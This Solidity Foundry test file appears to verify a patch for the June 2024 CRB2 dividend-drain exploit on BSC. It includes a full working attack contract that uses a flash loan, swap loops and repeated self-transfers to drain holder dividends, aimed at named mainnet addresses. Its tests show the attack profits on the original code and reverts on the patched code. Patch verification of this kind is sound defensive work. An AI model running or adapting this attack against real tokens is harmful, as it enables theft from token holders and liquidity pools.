// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the CRB2 (BSC, June 2024) dividend drain.
//
// The fix (patch/fix.diff): CRB2 stamps `_recipientTime[to] = block.timestamp` whenever an
// address receives CRB2, and the holder-dividend loop (_splitOtherToken2HolderUser) skips a
// holder whose balance arrived less than 60 seconds ago. The mapping is appended after every
// existing state variable. The patched runtime in patch/runtime/<address>.hex is the patched
// source compiled with the on-chain contract's exact settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// The attack consumes ~603M gas during execution on the original code (forge reports ~525M
// after the storage refund) and ~611M on the patched code (the extra `_recipientTime` writes and
// reads; the run reverts, so nothing is refunded). Both are far more than a BSC block allows, so
// forge must run without the fork's block gas limit:
//   _shared/run_poc.sh 2024-06-Crb2_exp --disable-block-gas-limit --gas-limit 2000000000 -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface ICRB2 is IERC20Like {
    function holderUsdtAmount() external view returns (uint256);
    function holderUsdtOverAmount() external view returns (uint256);
}

interface IRouterLike {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IPancakeV3PoolLike {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

address constant USER = 0x65bBA34C11aDd305cB2A1f8A68ceCbd6E75089Cd; // attacker EOA, profit receiver
ICRB2 constant CRB2 = ICRB2(0xee6De822159765daf0Fd72d71529d7ab026ec2f2);
IERC20Like constant USDT = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
address constant PAIR = 0x03b051dF794b36E1767cD083fFfDEbbF573eCDA6;
IPancakeV3PoolLike constant FLASH_POOL = IPancakeV3PoolLike(0x46Cf1cF8c69595804ba91dFdd8d6b960c9B0a7C4);
IRouterLike constant ROUTER = IRouterLike(0x10ED43C718714eb63d5aA57B78B54704E256024E);

/// The attack from test/Crb2_exp.sol (testExploit + pancakeV3FlashCallback), moved into its own
/// contract (the same code as the Playground's Crb2Drain) so it can run against both versions.
contract Crb2Attacker {
    function run() external {
        USDT.approve(address(ROUTER), type(uint256).max);
        CRB2.approve(address(ROUTER), type(uint256).max);
        FLASH_POOL.flash(address(this), 50_000 * 1e18, 0, new bytes(1));
    }

    function pancakeV3FlashCallback(uint256, uint256, bytes calldata) external {
        address[] memory buyPath = new address[](2);
        buyPath[0] = address(USDT);
        buyPath[1] = address(CRB2);
        address[] memory sellPath = new address[](2);
        sellPath[0] = address(CRB2);
        sellPath[1] = address(USDT);

        for (uint256 index = 0; index < 70; index++) {
            ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
                USDT.balanceOf(PAIR) / 10, 0, buyPath, address(this), block.timestamp
            );
            ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
                CRB2.balanceOf(address(this)), 0, sellPath, address(this), block.timestamp
            );
        }
        USDT.transfer(address(CRB2), 2000 * 1e18);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            6_635_861_088_657_488_493_824, 0, buyPath, USER, block.timestamp
        );

        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(1e18, 0, buyPath, address(this), block.timestamp);
        uint256 amount = CRB2.balanceOf(address(this)) / 10_000;
        for (uint256 index = 0; index < 100; index++) {
            CRB2.transfer(address(CRB2), amount);
        }
        USDT.transfer(address(CRB2), 2000 * 1e18);
        for (uint256 index = 0; index < 250; index++) {
            CRB2.transfer(address(CRB2), amount);
        }
        CRB2.transferFrom(USER, address(this), CRB2.balanceOf(USER) / 2);
        CRB2.transfer(address(CRB2), CRB2.balanceOf(address(this)) - amount * 10_000);
        USDT.transferFrom(USER, address(this), USDT.balanceOf(USER));

        for (uint256 index = 0; index < 3000; index++) {
            CRB2.transfer(address(CRB2), amount);
        }

        USDT.transfer(address(FLASH_POOL), 50_025 * 1e18);
        USDT.transfer(USER, USDT.balanceOf(address(this)));
    }
}

contract Crb2PatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xee6de822159765daf0fd72d71529d7ab026ec2f2.hex";
    uint256 constant START_NFT_INDEX_SLOT = 42; // ATOKEN.startNftIndex (forge inspect / solc storage layout)
    uint256 constant USER_HOLDER_INDEX = 2198; // USER's position in ATOKEN.HolderUser at the fork block

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 39_651_175);
        vm.label(address(CRB2), "CRB2");
        vm.label(address(USDT), "USDT");
        vm.label(PAIR, "CRB2/USDT pair");
        vm.label(USER, "attacker EOA");
    }

    function _applyPatch() internal {
        vm.etch(address(CRB2), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (Crb2Attacker attacker) {
        attacker = new Crb2Attacker();
        // testExploit(): the EOA approves the attack contract for both tokens.
        vm.startPrank(USER, USER);
        USDT.approve(address(attacker), type(uint256).max);
        CRB2.approve(address(attacker), type(uint256).max);
        vm.stopPrank();
    }

    /// Control: on the original CRB2 the attack nets the EOA ~15,099.29 USDT.
    function test_vulnerable_dividendDrain() public {
        Crb2Attacker attacker = _deployAttacker();
        uint256 pairBefore = USDT.balanceOf(PAIR);
        uint256 paidBefore = CRB2.holderUsdtOverAmount();
        uint256 bookedBefore = CRB2.holderUsdtAmount();
        emit log_named_decimal_uint("vulnerable: unpaid holder dividends before the attack", bookedBefore - paidBefore, 18);
        attacker.run();
        emit log_named_decimal_uint(
            "vulnerable: holder dividends booked during the attack", CRB2.holderUsdtAmount() - bookedBefore, 18
        );
        emit log_named_decimal_uint("vulnerable: attacker EOA USDT", USDT.balanceOf(USER), 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", USDT.balanceOf(PAIR), 18);
        emit log_named_decimal_uint(
            "vulnerable: holder dividends paid out", CRB2.holderUsdtOverAmount() - paidBefore, 18
        );
        assertGt(USDT.balanceOf(USER), 15_000e18, "attacker EOA should profit ~15.1k USDT");
    }

    /// The same attack on the patched CRB2: the EOA's freshly bought balance earns no dividend,
    /// the attack contract cannot repay the flash loan, and the whole transaction reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        Crb2Attacker attacker = _deployAttacker();
        uint256 userBefore = USDT.balanceOf(USER);
        uint256 pairBefore = USDT.balanceOf(PAIR);
        uint256 tokenBefore = USDT.balanceOf(address(CRB2));
        uint256 pairCrbBefore = CRB2.balanceOf(PAIR);

        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker EOA USDT", USDT.balanceOf(USER), 18);
        emit log_named_decimal_uint("patched: pair USDT", USDT.balanceOf(PAIR), 18);
        emit log_named_decimal_uint("patched: CRB2 contract USDT (dividend pot)", USDT.balanceOf(address(CRB2)), 18);
        assertEq(USDT.balanceOf(USER), userBefore, "attacker EOA gains nothing");
        assertEq(USDT.balanceOf(PAIR), pairBefore, "pair keeps its USDT");
        assertEq(CRB2.balanceOf(PAIR), pairCrbBefore, "pair keeps its CRB2");
        assertEq(USDT.balanceOf(address(CRB2)), tokenBefore, "dividend pot untouched");
    }

    /// Dividends still work: a holder who just received CRB2 is skipped in this block, and the
    /// same holder is paid once 60 seconds have passed.
    function test_patched_dividendsPaidAfterHoldingPeriod() public {
        _applyPatch();
        // Fund the dividend pot so a round actually pays (thisAmount > pending in the token).
        deal(address(USDT), address(CRB2), 10_000e18);

        address[] memory buyPath = new address[](2);
        buyPath[0] = address(USDT);
        buyPath[1] = address(CRB2);
        address carol = makeAddr("carol");
        deal(address(USDT), carol, 100e18);
        deal(address(USDT), USER, 10e18);
        vm.prank(carol);
        USDT.approve(address(ROUTER), type(uint256).max);
        vm.prank(USER, USER);
        USDT.approve(address(ROUTER), type(uint256).max);

        // 1) USER (a registered holder) buys more CRB2. The buy itself runs a dividend round that
        //    starts at USER's index: USER is skipped because its balance just changed.
        vm.store(address(CRB2), bytes32(START_NFT_INDEX_SLOT), bytes32(USER_HOLDER_INDEX));
        uint256 usdtBefore = USDT.balanceOf(USER);
        uint256 paidBefore = CRB2.holderUsdtOverAmount();
        vm.prank(USER, USER);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(10e18, 0, buyPath, USER, block.timestamp);
        assertEq(USDT.balanceOf(USER), usdtBefore - 10e18, "USER spent 10 USDT and got no dividend");
        assertGt(CRB2.holderUsdtOverAmount(), paidBefore, "the other holders in the round were paid");

        // 2) Same block: another round at USER's index still skips USER.
        vm.store(address(CRB2), bytes32(START_NFT_INDEX_SLOT), bytes32(USER_HOLDER_INDEX));
        usdtBefore = USDT.balanceOf(USER);
        vm.prank(carol, carol);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(10e18, 0, buyPath, carol, block.timestamp);
        assertEq(USDT.balanceOf(USER), usdtBefore, "still inside the 60 s window: no dividend");

        // 3) 61 seconds later the same holder is paid its pro-rata dividend.
        vm.warp(block.timestamp + 61);
        vm.roll(block.number + 21);
        vm.store(address(CRB2), bytes32(START_NFT_INDEX_SLOT), bytes32(USER_HOLDER_INDEX));
        usdtBefore = USDT.balanceOf(USER);
        vm.prank(carol, carol);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(10e18, 0, buyPath, carol, block.timestamp);
        uint256 dividend = USDT.balanceOf(USER) - usdtBefore;
        emit log_named_decimal_uint("patched: USER dividend after 60 s", dividend, 18);
        assertGt(dividend, 0, "holder is paid after the holding period");
        assertGt(CRB2.balanceOf(USER), 0);
    }
}
